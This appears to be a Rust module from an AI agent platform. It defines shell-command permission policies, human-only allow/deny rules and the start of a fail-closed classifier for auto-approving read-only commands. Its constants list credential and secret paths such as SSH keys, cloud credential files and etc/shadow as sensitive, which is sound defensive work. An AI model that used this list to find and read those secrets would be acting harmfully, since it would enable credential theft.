//! Typed [`AgentPermissionPolicy`] and strict, fail-closed, pure-Rust shell-command classifier
//! used by approval brokers and tool packages to auto-allow provably read-only inspection
//! commands (or workspace-scoped non-destructive commands when configured) without prompting.

use impromptu_core::redact::REDACTED;
use impromptu_core::state::{
    is_human_principal, Caller, CommitError, CommitOp, EventFilter, EventQuery, Node, Precondition,
    StoreBackend, StoreBackendExt, StoreEventKind, PERMISSION_DENIED_PREFIX,
};
use impromptu_core::tool::DoorClass;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeSet;
use std::path::{Component, Path, PathBuf};

/// Store event emitted whenever a shell permission request is auto-approved by policy.
pub const EVENT_PERMISSION_AUTO_ALLOWED: &str = "agents.permission_auto_allowed";
/// `InteractionDecision::decided_by` marker for non-fatal permission timeout denials.
pub const DECIDED_BY_POLICY_TIMEOUT: &str = "policy:timeout";
/// Prefix shared by `InteractionDecision::decided_by` values for policy auto-approvals.
pub const DECIDED_BY_AUTO_ALLOW_PREFIX: &str = "policy:auto_allow_";
/// Prefix for `InteractionDecision::decided_by` when approved by a saved [`PermissionRule`].
pub const DECIDED_BY_AUTO_ALLOW_RULE_PREFIX: &str = "policy:auto_allow_rule:";
/// Prefix for `InteractionDecision::decided_by` when denied by a saved [`PermissionRule`].
pub const DECIDED_BY_DENY_RULE_PREFIX: &str = "policy:deny_rule:";

/// Owner-only Store policy node prefix covering [`PERMISSION_RULES_NODE_ID`].
pub const PERMISSION_RULES_NODE_PREFIX: &str = "policy:tool_access";
/// Canonical Store node ID storing durable [`PermissionRulesDoc`] rules.
///
/// Covered by the seeded `policy:tool_access` Owner-only `protected_node_id_prefixes` and
/// `policy:rbac` (`write_party.agent = None`, `min_write_role = Owner`), the host-protected
/// `policy:` tag prefix, and read-side server-stamped `NodePut` human-actor verification.
pub const PERMISSION_RULES_NODE_ID: &str = "policy:tool_access.rules";
/// Canonical policy kind tag required on [`PERMISSION_RULES_NODE_ID`].
pub const PERMISSION_RULES_KIND_TAG: &str = "kind:policy";
/// Host-protected (`policy:`-prefixed) tag required on [`PERMISSION_RULES_NODE_ID`].
pub const PERMISSION_RULES_TAG: &str = "policy:permission_rules";
/// Current schema version for [`PermissionRulesDoc`].
pub const PERMISSION_RULES_SCHEMA_VERSION: u32 = 1;
/// Maximum number of durable [`PermissionRule`] entries stored in [`PermissionRulesDoc`].
pub const MAX_PERMISSION_RULES: usize = 256;

const MAX_RULE_MATCHERS: usize = 32;
const MAX_RULE_ID_BYTES: usize = 128;
const MAX_RULE_SCOPE_BYTES: usize = 256;
const MAX_RULE_PATH_BYTES: usize = 4096;
const PERMISSION_RULES_CAS_RETRIES: usize = 4;
const PERMISSION_RULES_PROVENANCE_LIMIT: usize = 64;

const MAX_COMMAND_BYTES: usize = 4096;
const MAX_CHAIN_SEGMENTS: usize = 8;
const MAX_ARGS_PER_SEGMENT: usize = 64;

const TRUSTED_BIN_PREFIXES: &[&str] = &[
    "/bin/",
    "/usr/bin/",
    "/usr/local/bin/",
    "/opt/homebrew/bin/",
];

const COMMAND_INPUT_KEYS: &[&str] = &[
    "command",
    "cmd",
    "CommandLine",
    "command_line",
    "commandLine",
    "shell_command",
];

const CWD_INPUT_KEYS: &[&str] = &[
    "cwd",
    "Cwd",
    "workdir",
    "working_directory",
    "workingDirectory",
    "dir",
    "directory",
    "dir_path",
];

const BACKGROUND_INPUT_KEYS: &[&str] = &["background", "is_background", "run_in_background"];

const BENIGN_SHELL_META_KEYS: &[&str] = &[
    "timeout",
    "timeout_ms",
    "timeout_seconds",
    "timeoutMs",
    "description",
    "reason",
    "SafeToAutoRun",
    "WaitMsBeforeAsync",
    "Blocking",
    "OutputPriority",
    "item_id",
    "verbose",
    "explanation",
    "justification",
];

const SENSITIVE_PATH_COMPONENTS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".gpg",
    ".netrc",
    ".git-credentials",
    ".npmrc",
    ".pypirc",
    ".env",
    ".docker",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
    "application_default_credentials.json",
    "credentials.db",
    "access_tokens.db",
    "legacy_credentials",
];

const SENSITIVE_PATH_SUFFIXES: &[&str] = &[".pem", ".key", ".p12", ".pfx", ".kdbx", ".keystore"];

const SENSITIVE_SUBPATHS: &[&str] = &[
    ".aws/credentials",
    ".aws/config",
    ".kube/config",
    ".config/gcloud/credentials",
    ".config/gcloud/access_tokens",
    ".config/gh/hosts.yml",
    "etc/shadow",
    "etc/gshadow",
    "etc/master.passwd",
    "etc/sudoers",
];

/// Configurable shell-command permission policy for peer agent sessions
/// (`[plugins.agents].permission_policy`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum AgentPermissionPolicy {
    /// Auto-approve provably read-only inspection commands; prompt for everything else.
    #[default]
    AutoAllowReadOnly,
    /// Prompt via Inbox for every shell command.
    AlwaysAsk,
    /// Auto-approve provably read-only commands plus strictly allowlisted, non-destructive
    /// commands whose working directory and path arguments stay inside the session workspace.
    AutoAllowInWorkspace,
    /// Opt-in Turbo mode: auto-approve all commands and tools except explicit `Deny` rules,
    /// `denied_tools`, `PolicyAction::Deny` doors, and `always_ask_tools`.
    AutoAllowAll,
}

impl AgentPermissionPolicy {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::AutoAllowReadOnly => "auto_allow_read_only",
            Self::AlwaysAsk => "always_ask",
            Self::AutoAllowInWorkspace => "auto_allow_in_workspace",
            Self::AutoAllowAll => "auto_allow_all",
        }
    }

    pub const fn decided_by(self) -> &'static str {
        match self {
            Self::AutoAllowReadOnly => "policy:auto_allow_read_only",
            Self::AlwaysAsk => "policy:always_ask",
            Self::AutoAllowInWorkspace => "policy:auto_allow_in_workspace",
            Self::AutoAllowAll => "policy:auto_allow_all",
        }
    }
}

/// Decision effect of a [`PermissionRule`]. `Deny` always takes precedence over `Allow`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum RuleEffect {
    Allow,
    Deny,
}

/// Action predicate (`what`) inside a [`PermissionRule`]. Multiple entries are OR'd; an empty
/// `what` list matches any action (equivalent to [`ActionMatcher::Any`]).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "kind", content = "value", rename_all = "snake_case", deny_unknown_fields)]
pub enum ActionMatcher {
    /// Matches a tool name (trimmed, ASCII case-insensitive).
    Tool(String),
    /// Matches an unambiguous shell invocation whose trimmed command equals this string.
    ShellExact(String),
    /// Matches a shell command by argv token prefix (e.g. `"cargo"` or `"git status"`).
    ///
    /// For `Allow` rules, only matches a single simple command (no chaining, pipes, or redirects)
    /// whose effective class is `Read` or `TwoWay` — never `OneWay` or opaque shell commands.
    ShellPrefix(String),
    /// Matches by effective [`DoorClass`]. For `Allow`, `TwoWay` covers `Read` and `TwoWay`, while
    /// `OneWay` matches only `OneWay`; for `Deny`, each class matches strictly itself.
    Class(DoorClass),
    /// Wildcard (`*` / Turbo) matching any tool or shell command, including `OneWay`.
    Any,
}

/// Scope predicate (`where`) inside a [`PermissionRule`]. Multiple entries are AND'd; an empty
/// `where_scopes` list matches everywhere.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "kind", content = "value", rename_all = "snake_case", deny_unknown_fields)]
pub enum ScopeMatcher {
    /// Matches when the effective working directory lies within this non-root absolute directory
    /// (component-wise). For `Allow` on `TwoWay` shell commands, all path arguments must also stay
    /// within this prefix.
    PathPrefix(String),
    /// Matches when the normalized session workspace root equals this non-root absolute path (and
    /// any explicit command `cwd` stays inside it).
    Workspace(String),
    /// Matches a normalized channel name (leading `#` stripped, ASCII lowercase).
    Channel(String),
    /// Matches a normalized thread ID (leading `node:` stripped).
    Thread(String),
}

/// Lifetime (`when`) of a [`PermissionRule`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "kind", content = "value", rename_all = "snake_case", deny_unknown_fields)]
pub enum RuleLifetime {
    /// Ephemeral single-call approval; never persisted and never matched as a stored rule.
    Once,
    /// Active only for the named agent session ID.
    Session(String),
    /// Active strictly while `now_ms < expires_at_ms`.
    Until(i64),
    /// Durable until explicitly revoked.
    Always,
}

/// Unified `(effect, what[], where[], when)` permission rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PermissionRule {
    pub id: String,
    pub effect: RuleEffect,
    /// Empty means `*` (equivalent to [`ActionMatcher::Any`]); multiple matchers are OR'd.
    pub what: Vec<ActionMatcher>,
    /// Empty means everywhere; multiple scopes are AND'd.
    #[serde(rename = "where")]
    pub where_scopes: Vec<ScopeMatcher>,
    pub when: RuleLifetime,
    pub created_at_ms: i64,
    pub created_by: String,
}

/// Versioned document stored at [`PERMISSION_RULES_NODE_ID`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PermissionRulesDoc {
    pub schema_version: u32,
    /// Optional human-owner autonomy default override (takes precedence over local config when set,
    /// enabling live autonomy switching in Direct-Store mode).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub default_policy: Option<AgentPermissionPolicy>,
    pub rules: Vec<PermissionRule>,
}

impl Default for PermissionRulesDoc {
    fn default() -> Self {
        Self {
            schema_version: PERMISSION_RULES_SCHEMA_VERSION,
            default_policy: None,
            rules: Vec::new(),
        }
    }
}

/// Context for evaluating [`PermissionRule`]s against a single permission request.
#[derive(Debug, Clone)]
pub struct PermissionRuleRequest<'a> {
    pub tool_name: &'a str,
    pub door: DoorClass,
    pub shell: &'a ShellPermissionMatch,
    pub session_id: &'a str,
    pub workspace_root: Option<&'a Path>,
    pub channel: Option<&'a str>,
    pub thread_id: Option<&'a str>,
    pub now_ms: i64,
}

/// Winning rule returned by [`evaluate_permission_rules`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PermissionRuleMatch {
    pub rule_id: String,
    pub effect: RuleEffect,
}

/// Computes the fail-closed effective [`DoorClass`] of a permission request.
///
/// Shell invocations never trust a runtime-reported `Read` or `TwoWay` label: only provably
/// read-only commands classify as `Read`, only allowlisted workspace-scoped non-destructive
/// commands classify as `TwoWay`, and all other (or unparseable) shell commands classify as
/// `OneWay`.
pub fn effective_permission_class(
    door: DoorClass,
    shell: &ShellPermissionMatch,
    workspace_root: Option<&Path>,
) -> DoorClass {
    match shell {
        ShellPermissionMatch::Shell(inv) => {
            if is_provably_read_only_shell_command(&inv.command) {
                DoorClass::Read
            } else if workspace_root.is_some_and(|ws| {
                is_workspace_scoped_non_destructive_shell_command(
                    &inv.command,
                    inv.cwd.as_deref().map(Path::new),
                    ws,
                )
            }) {
                DoorClass::TwoWay
            } else {
                DoorClass::OneWay
            }
        }
        ShellPermissionMatch::ShellUnparseable => DoorClass::OneWay,
        ShellPermissionMatch::NotShell => door,
    }
}

fn normalize_channel_scope(raw: &str) -> String {
    raw.trim()
        .trim_start_matches('#')
        .trim()
        .to_ascii_lowercase()
}

fn normalize_thread_scope(raw: &str) -> &str {
    let t = raw.trim();
    t.strip_prefix("node:").unwrap_or(t).trim()
}

pub(crate) fn normalize_non_root_abs_path(raw: &str) -> Option<PathBuf> {
    let t = raw.trim();
    if t.is_empty() || t.len() > MAX_RULE_PATH_BYTES || t.chars().any(char::is_control) {
        return None;
    }
    let norm = normalize_abs_path(Path::new(t))?;
    norm.parent()?;
    Some(norm)
}

fn resolve_effective_cwd(
    shell: &ShellPermissionMatch,
    workspace_root: Option<&Path>,
) -> Option<PathBuf> {
    let norm_ws = workspace_root.and_then(normalize_abs_path);
    let raw_cwd = match shell {
        ShellPermissionMatch::Shell(inv) => inv.cwd.as_deref(),
        ShellPermissionMatch::ShellUnparseable | ShellPermissionMatch::NotShell => None,
    };
    match raw_cwd {
        Some(c) => {
            let t = c.trim();
            if t.is_empty() {
                return norm_ws;
            }
            if t.starts_with('~') || contains_redaction(t) {
                return None;
            }
            let p = Path::new(t);
            if p.is_absolute() {
                normalize_abs_path(p)
            } else {
                normalize_abs_path(&norm_ws?.join(p))
            }
        }
        None => norm_ws,
    }
}

pub(crate) fn is_valid_rule_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= MAX_RULE_ID_BYTES
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b':' | b'-'))
}

impl PermissionRule {
    /// Validates a [`PermissionRule`]'s ID, human `created_by`, matchers, scopes, and lifetime
    /// parameters, allowing ephemeral [`RuleLifetime::Once`] for in-flight protocol grants.
    pub fn validate_shape(&self) -> Result<(), String> {
        if !is_valid_rule_id(&self.id) {
            return Err(format!("invalid permission rule id '{}'", self.id));
        }
        if !is_human_principal(self.created_by.trim()) {
            return Err(format!(
                "permission rule '{}' created_by '{}' must be human:<id>",
                self.id, self.created_by
            ));
        }
        if self.what.len() > MAX_RULE_MATCHERS {
            return Err(format!(
                "permission rule '{}' exceeds {MAX_RULE_MATCHERS} 'what' matchers",
                self.id
            ));
        }
        if self.where_scopes.len() > MAX_RULE_MATCHERS {
            return Err(format!(
                "permission rule '{}' exceeds {MAX_RULE_MATCHERS} 'where' scopes",
                self.id
            ));
        }
        for m in &self.what {
            match m {
                ActionMatcher::Tool(name) => {
                    let t = name.trim();
                    if t.is_empty()
                        || t.len() > MAX_RULE_SCOPE_BYTES
                        || t.chars().any(char::is_control)
                    {
                        return Err(format!("permission rule '{}' has invalid tool matcher", self.id));
                    }
                }
                ActionMatcher::ShellExact(cmd) => {
                    let t = cmd.trim();
                    if t.is_empty() || t.len() > MAX_COMMAND_BYTES || contains_redaction(t) {
                        return Err(format!(
                            "permission rule '{}' has invalid shell_exact matcher",
                            self.id
                        ));
                    }
                }
                ActionMatcher::ShellPrefix(pfx) => {
                    let t = pfx.trim();
                    if parse_single_simple_argv(t).is_none() {
                        return Err(format!(
                            "permission rule '{}' has invalid shell_prefix matcher",
                            self.id
                        ));
                    }
                }
                ActionMatcher::Class(_) | ActionMatcher::Any => {}
            }
        }
        for s in &self.where_scopes {
            match s {
                ScopeMatcher::PathPrefix(p) | ScopeMatcher::Workspace(p) => {
                    if normalize_non_root_abs_path(p).is_none() {
                        return Err(format!(
                            "permission rule '{}' requires a non-root absolute path scope",
                            self.id
                        ));
                    }
                }
                ScopeMatcher::Channel(c) => {
                    let norm = normalize_channel_scope(c);
                    if norm.is_empty()
                        || norm.len() > MAX_RULE_ID_BYTES
                        || norm.chars().any(char::is_control)
                    {
                        return Err(format!(
                            "permission rule '{}' has invalid channel scope",
                            self.id
                        ));
                    }
                }
                ScopeMatcher::Thread(th) => {
                    let norm = normalize_thread_scope(th);
                    if norm.is_empty()
                        || norm.len() > MAX_RULE_SCOPE_BYTES
                        || norm.chars().any(char::is_control)
                    {
                        return Err(format!(
                            "permission rule '{}' has invalid thread scope",
                            self.id
                        ));
                    }
                }
            }
        }
        match &self.when {
            RuleLifetime::Once | RuleLifetime::Always => {}
            RuleLifetime::Session(sid) => {
                let t = sid.trim();
                if t.is_empty()
                    || t.len() > MAX_RULE_SCOPE_BYTES
                    || t.chars().any(char::is_control)
                {
                    return Err(format!(
                        "permission rule '{}' has invalid session lifetime",
                        self.id
                    ));
                }
            }
            RuleLifetime::Until(expires_at_ms) => {
                if *expires_at_ms <= 0 {
                    return Err(format!(
                        "permission rule '{}' has non-positive expiry timestamp",
                        self.id
                    ));
                }
            }
        }
        Ok(())
    }

    /// Validates a [`PermissionRule`] for durable Store persistence (rejecting `Once`, non-human
    /// `created_by`, empty/redacted matchers, relative/root path scopes, and malformed prefixes).
    pub fn validate_persisted(&self) -> Result<(), String> {
        self.validate_shape()?;
        if matches!(self.when, RuleLifetime::Once) {
            return Err(format!(
                "permission rule '{}' uses ephemeral 'once' lifetime and cannot be persisted",
                self.id
            ));
        }
        Ok(())
    }

    /// Returns `true` when this rule is active at `req.now_ms` and matches `req`'s action and
    /// every scope in `where_scopes`.
    pub fn matches(&self, req: &PermissionRuleRequest<'_>) -> bool {
        if !self.when.is_active(req.session_id, req.now_ms) {
            return false;
        }
        let eff_class = effective_permission_class(req.door, req.shell, req.workspace_root);
        let what_ok = self.what.is_empty()
            || self
                .what
                .iter()
                .any(|m| m.matches(self.effect, req, eff_class));
        if !what_ok {
            return false;
        }
        self.where_scopes
            .iter()
            .all(|s| s.matches(self.effect, req, eff_class))
    }
}

impl RuleLifetime {
    /// Returns `true` when this lifetime is active for `session_id` at `now_ms`.
    pub fn is_active(&self, session_id: &str, now_ms: i64) -> bool {
        match self {
            Self::Once => false,
            Self::Session(sid) => {
                let a = sid.trim();
                !a.is_empty() && a == session_id.trim()
            }
            Self::Until(expires_at_ms) => now_ms < *expires_at_ms,
            Self::Always => true,
        }
    }
}

fn argv_starts_with(argv: &[String], prefix: &[String]) -> bool {
    if prefix.is_empty() || argv.len() < prefix.len() {
        return false;
    }
    let Some(exe) = resolve_executable_name(&argv[0]) else {
        return false;
    };
    let Some(pfx_exe) = resolve_executable_name(&prefix[0]) else {
        return false;
    };
    exe == pfx_exe && argv[1..prefix.len()] == prefix[1..]
}

fn strip_trusted_bin_prefix(s: &str) -> &str {
    TRUSTED_BIN_PREFIXES
        .iter()
        .find_map(|pfx| s.strip_prefix(pfx))
        .unwrap_or(s)
}

fn raw_segment_starts_with_prefix(cmd: &str, prefix: &str) -> bool {
    let p = strip_trusted_bin_prefix(prefix.trim());
    if p.is_empty() {
        return false;
    }
    cmd.split([';', '|', '&', '\n', '\r', '(', ')', '{', '}'])
        .any(|seg| {
            let s = strip_trusted_bin_prefix(seg.trim());
            s.strip_prefix(p)
                .is_some_and(|rest| rest.is_empty() || rest.starts_with(char::is_whitespace))
        })
}

impl ActionMatcher {
    fn matches(
        &self,
        effect: RuleEffect,
        req: &PermissionRuleRequest<'_>,
        eff_class: DoorClass,
    ) -> bool {
        match self {
            Self::Any => true,
            Self::Tool(name) => {
                let t = name.trim();
                !t.is_empty() && req.tool_name.trim().eq_ignore_ascii_case(t)
            }
            Self::ShellExact(exact) => {
                let t = exact.trim();
                if t.is_empty() || contains_redaction(t) {
                    return false;
                }
                matches!(req.shell, ShellPermissionMatch::Shell(inv) if inv.command.trim() == t)
            }
            Self::ShellPrefix(pfx) => {
                let ShellPermissionMatch::Shell(inv) = req.shell else {
                    return false;
                };
                let Some(prefix_argv) = parse_single_simple_argv(pfx.trim()) else {
                    return false;
                };
                match effect {
                    RuleEffect::Allow => {
                        if eff_class == DoorClass::OneWay {
                            return false;
                        }
                        parse_single_simple_argv(&inv.command)
                            .is_some_and(|argv| argv_starts_with(&argv, &prefix_argv))
                    }
                    RuleEffect::Deny => {
                        if let Some(stages) = parse_shell_chain(&inv.command, true) {
                            stages
                                .iter()
                                .any(|st| argv_starts_with(&st.argv, &prefix_argv))
                        } else {
                            raw_segment_starts_with_prefix(&inv.command, pfx)
                        }
                    }
                }
            }
            Self::Class(cls) => match effect {
                RuleEffect::Allow => match cls {
                    DoorClass::Read => eff_class == DoorClass::Read,
                    DoorClass::TwoWay => matches!(eff_class, DoorClass::Read | DoorClass::TwoWay),
                    DoorClass::OneWay => eff_class == DoorClass::OneWay,
                },
                RuleEffect::Deny => eff_class == *cls,
            },
        }
    }
}

impl ScopeMatcher {
    fn matches(
        &self,
        effect: RuleEffect,
        req: &PermissionRuleRequest<'_>,
        eff_class: DoorClass,
    ) -> bool {
        match self {
            Self::PathPrefix(p) => {
                let Some(norm_prefix) = normalize_non_root_abs_path(p) else {
                    return false;
                };
                let Some(eff_cwd) = resolve_effective_cwd(req.shell, req.workspace_root) else {
                    return false;
                };
                if !eff_cwd.starts_with(&norm_prefix) {
                    return false;
                }
                if effect == RuleEffect::Allow && eff_class == DoorClass::TwoWay {
                    if let ShellPermissionMatch::Shell(inv) = req.shell {
                        return is_workspace_scoped_non_destructive_shell_command(
                            &inv.command,
                            Some(&eff_cwd),
                            &norm_prefix,
                        );
                    }
                }
                true
            }
            Self::Workspace(ws) => {
                let Some(norm_ws) = normalize_non_root_abs_path(ws) else {
                    return false;
                };
                let Some(ctx_ws) = req.workspace_root.and_then(normalize_abs_path) else {
                    return false;
                };
                if ctx_ws != norm_ws {
                    return false;
                }
                if effect == RuleEffect::Allow {
                    return resolve_effective_cwd(req.shell, Some(&ctx_ws))
                        .is_some_and(|cwd| cwd.starts_with(&norm_ws));
                }
                true
            }
            Self::Channel(ch) => {
                let want = normalize_channel_scope(ch);
                !want.is_empty()
                    && req
                        .channel
                        .is_some_and(|got| normalize_channel_scope(got) == want)
            }
            Self::Thread(th) => {
                let want = normalize_thread_scope(th);
                !want.is_empty()
                    && req
                        .thread_id
                        .is_some_and(|got| normalize_thread_scope(got) == want)
            }
        }
    }
}

impl PermissionRulesDoc {
    /// Parses and strictly validates a [`PermissionRulesDoc`] JSON body.
    pub fn from_value(body: &Value) -> Result<Self, String> {
        if body.get("body_truncated").and_then(Value::as_bool) == Some(true) {
            return Err(format!("'{PERMISSION_RULES_NODE_ID}' body is truncated"));
        }
        let doc: Self = serde_json::from_value(body.clone())
            .map_err(|e| format!("invalid '{PERMISSION_RULES_NODE_ID}' body: {e}"))?;
        doc.validate()?;
        Ok(doc)
    }

    /// Validates schema version, bounds, unique rule IDs, and every rule's persistence invariants.
    pub fn validate(&self) -> Result<(), String> {
        if self.schema_version != PERMISSION_RULES_SCHEMA_VERSION {
            return Err(format!(
                "unsupported '{PERMISSION_RULES_NODE_ID}' schema_version {} (expected {PERMISSION_RULES_SCHEMA_VERSION})",
                self.schema_version
            ));
        }
        if self.rules.len() > MAX_PERMISSION_RULES {
            return Err(format!(
                "'{PERMISSION_RULES_NODE_ID}' exceeds maximum of {MAX_PERMISSION_RULES} rules"
            ));
        }
        let mut seen = BTreeSet::new();
        for rule in &self.rules {
            rule.validate_persisted()?;
            if !seen.insert(rule.id.as_str()) {
                return Err(format!(
                    "duplicate permission rule id '{}' in '{PERMISSION_RULES_NODE_ID}'",
                    rule.id
                ));
            }
        }
        Ok(())
    }
}

/// Evaluates `rules` against `req` with strict `Deny > Allow` precedence regardless of order.
pub fn evaluate_permission_rules(
    rules: &[PermissionRule],
    req: &PermissionRuleRequest<'_>,
) -> Option<PermissionRuleMatch> {
    let mut first_allow: Option<&PermissionRule> = None;
    for rule in rules {
        if !rule.matches(req) {
            continue;
        }
        match rule.effect {
            RuleEffect::Deny => {
                return Some(PermissionRuleMatch {
                    rule_id: rule.id.clone(),
                    effect: RuleEffect::Deny,
                });
            }
            RuleEffect::Allow => {
                if first_allow.is_none() {
                    first_allow = Some(rule);
                }
            }
        }
    }
    first_allow.map(|rule| PermissionRuleMatch {
        rule_id: rule.id.clone(),
        effect: RuleEffect::Allow,
    })
}

/// Returns `true` when `node_id` falls inside the reserved [`PERMISSION_RULES_NODE_PREFIX`].
pub fn is_permission_rules_node_id(node_id: &str) -> bool {
    node_id.trim().starts_with(PERMISSION_RULES_NODE_PREFIX)
}

/// Verifies ownership, required protected tags, server-stamped `NodePut` human provenance for
/// `node.version`, and strict schema validity of a live [`PERMISSION_RULES_NODE_ID`] node.
pub fn verify_permission_rules_node(
    store: &dyn StoreBackend,
    node: &Node,
) -> Result<PermissionRulesDoc, String> {
    if node.id.trim() != PERMISSION_RULES_NODE_ID || node.deleted {
        return Err(format!(
            "unexpected or deleted permission rules node '{}'",
            node.id
        ));
    }
    if !is_human_principal(node.owner.trim()) {
        return Err(format!(
            "{PERMISSION_DENIED_PREFIX}'{PERMISSION_RULES_NODE_ID}' owned by '{}' (requires human:<id>)",
            node.owner
        ));
    }
    if !node.has_tag(PERMISSION_RULES_KIND_TAG) || !node.has_tag(PERMISSION_RULES_TAG) {
        return Err(format!(
            "{PERMISSION_DENIED_PREFIX}'{PERMISSION_RULES_NODE_ID}' missing required tags ['{PERMISSION_RULES_KIND_TAG}', '{PERMISSION_RULES_TAG}']"
        ));
    }
    let node_put = StoreEventKind::NodePut.as_str();
    let events = store
        .events_query(EventQuery {
            since_seq: 0,
            any_of: vec![EventFilter {
                kinds: vec![node_put.to_string()],
                targets: vec![PERMISSION_RULES_NODE_ID.to_string()],
                ..Default::default()
            }],
            omit_payload_body: true,
            descending: true,
            limit: Some(PERMISSION_RULES_PROVENANCE_LIMIT),
            ..Default::default()
        })
        .map_err(|e| format!("read provenance for '{PERMISSION_RULES_NODE_ID}': {e}"))?;
    let mut saw_human_put = false;
    for ev in &events {
        if ev.kind != node_put || ev.target.trim() != PERMISSION_RULES_NODE_ID {
            continue;
        }
        if ev.payload.get("version").and_then(Value::as_u64) != Some(node.version) {
            continue;
        }
        if !is_human_principal(ev.actor.trim()) {
            return Err(format!(
                "{PERMISSION_DENIED_PREFIX}'{PERMISSION_RULES_NODE_ID}' v{} was modified by non-human '{}'",
                node.version, ev.actor
            ));
        }
        saw_human_put = true;
    }
    if !saw_human_put {
        return Err(format!(
            "{PERMISSION_DENIED_PREFIX}'{PERMISSION_RULES_NODE_ID}' v{} lacks human NodePut provenance",
            node.version
        ));
    }
    PermissionRulesDoc::from_value(&node.body)
}

/// Loads and verifies the durable [`PermissionRulesDoc`] from `store`, returning `Ok(None)` when
/// [`PERMISSION_RULES_NODE_ID`] is absent or deleted.
pub fn load_permission_rules(
    store: &dyn StoreBackend,
) -> Result<Option<PermissionRulesDoc>, String> {
    match store.node_get(PERMISSION_RULES_NODE_ID)? {
        None => Ok(None),
        Some(node) if node.deleted => Ok(None),
        Some(node) => verify_permission_rules_node(store, &node).map(Some),
    }
}

fn mutate_permission_rules<F>(
    store: &dyn StoreBackend,
    caller: &Caller,
    mut edit: F,
) -> Result<PermissionRulesDoc, String>
where
    F: FnMut(&mut PermissionRulesDoc, &str) -> Result<bool, String>,
{
    let actor = caller.principal.trim();
    if !is_human_principal(actor) {
        return Err(format!(
            "{PERMISSION_DENIED_PREFIX}caller '{actor}' cannot modify '{PERMISSION_RULES_NODE_ID}' (requires human:<id>)"
        ));
    }
    for attempt in 0..PERMISSION_RULES_CAS_RETRIES {
        let (expected, owner, mut doc) = match store.node_get(PERMISSION_RULES_NODE_ID)? {
            None => (0, actor.to_string(), PermissionRulesDoc::default()),
            Some(node) if node.deleted => {
                (node.version, actor.to_string(), PermissionRulesDoc::default())
            }
            Some(node) => {
                let parsed = verify_permission_rules_node(store, &node)?;
                (node.version, node.owner.trim().to_string(), parsed)
            }
        };
        if !edit(&mut doc, actor)? {
            return Ok(doc);
        }
        doc.validate()?;
        let body = serde_json::to_value(&doc)
            .map_err(|e| format!("serialize '{PERMISSION_RULES_NODE_ID}': {e}"))?;
        let pre = [Precondition::NodeVersion {
            id: PERMISSION_RULES_NODE_ID.to_string(),
            expected,
        }];
        let ops = [CommitOp::PutNode {
            id: Some(PERMISSION_RULES_NODE_ID.to_string()),
            tags: vec![
                PERMISSION_RULES_KIND_TAG.to_string(),
                PERMISSION_RULES_TAG.to_string(),
            ],
            owner,
            body,
        }];
        match store.commit_as(caller, &pre, &ops) {
            Ok(_) => return Ok(doc),
            Err(CommitError::PreconditionFailed(_))
                if attempt + 1 < PERMISSION_RULES_CAS_RETRIES =>
            {
                continue;
            }
            Err(e) => return Err(format!("commit '{PERMISSION_RULES_NODE_ID}': {e}")),
        }
    }
    Err(format!(
        "commit '{PERMISSION_RULES_NODE_ID}': exhausted CAS retries"
    ))
}

/// CAS-upserts a durable [`PermissionRule`] into [`PERMISSION_RULES_NODE_ID`] as a `human:*`
/// caller, stamping `created_by` from `caller.principal`. Rejects `RuleLifetime::Once`.
pub fn save_permission_rule(
    store: &dyn StoreBackend,
    caller: &Caller,
    rule: PermissionRule,
) -> Result<PermissionRulesDoc, String> {
    mutate_permission_rules(store, caller, |doc, actor| {
        let mut next = rule.clone();
        next.created_by = actor.to_string();
        next.validate_persisted()?;
        if let Some(slot) = doc.rules.iter_mut().find(|r| r.id == next.id) {
            *slot = next;
        } else {
            doc.rules.push(next);
        }
        Ok(true)
    })
}

/// CAS-removes the [`PermissionRule`] with `rule_id` from [`PERMISSION_RULES_NODE_ID`] as a
/// `human:*` caller.
pub fn revoke_permission_rule(
    store: &dyn StoreBackend,
    caller: &Caller,
    rule_id: &str,
) -> Result<PermissionRulesDoc, String> {
    let target = rule_id.trim();
    if target.is_empty() {
        return Err("permission rule id must not be empty".into());
    }
    mutate_permission_rules(store, caller, |doc, _| {
        let before = doc.rules.len();
        doc.rules.retain(|r| r.id != target);
        Ok(doc.rules.len() != before)
    })
}

/// CAS-updates the optional `default_policy` override in [`PERMISSION_RULES_NODE_ID`] as a
/// `human:*` caller.
pub fn set_default_permission_policy(
    store: &dyn StoreBackend,
    caller: &Caller,
    policy: Option<AgentPermissionPolicy>,
) -> Result<PermissionRulesDoc, String> {
    mutate_permission_rules(store, caller, |doc, _| {
        if doc.default_policy == policy {
            return Ok(false);
        }
        doc.default_policy = policy;
        Ok(true)
    })
}

/// Unambiguous shell command invocation extracted from a permission `input_preview`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellInvocation {
    pub command: String,
    pub cwd: Option<String>,
}

/// Classification of whether a permission request represents a shell invocation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellPermissionMatch {
    /// Not a shell execution tool; use standard `DoorClass` policy evaluation.
    NotShell,
    /// A shell execution tool whose payload is missing, ambiguous, redacted, MCP-scoped,
    /// backgrounded, or carries unrecognized/override fields (must fail closed to Inbox).
    ShellUnparseable,
    /// A clean, unambiguous shell invocation eligible for [`AgentPermissionPolicy`] checks.
    Shell(ShellInvocation),
}

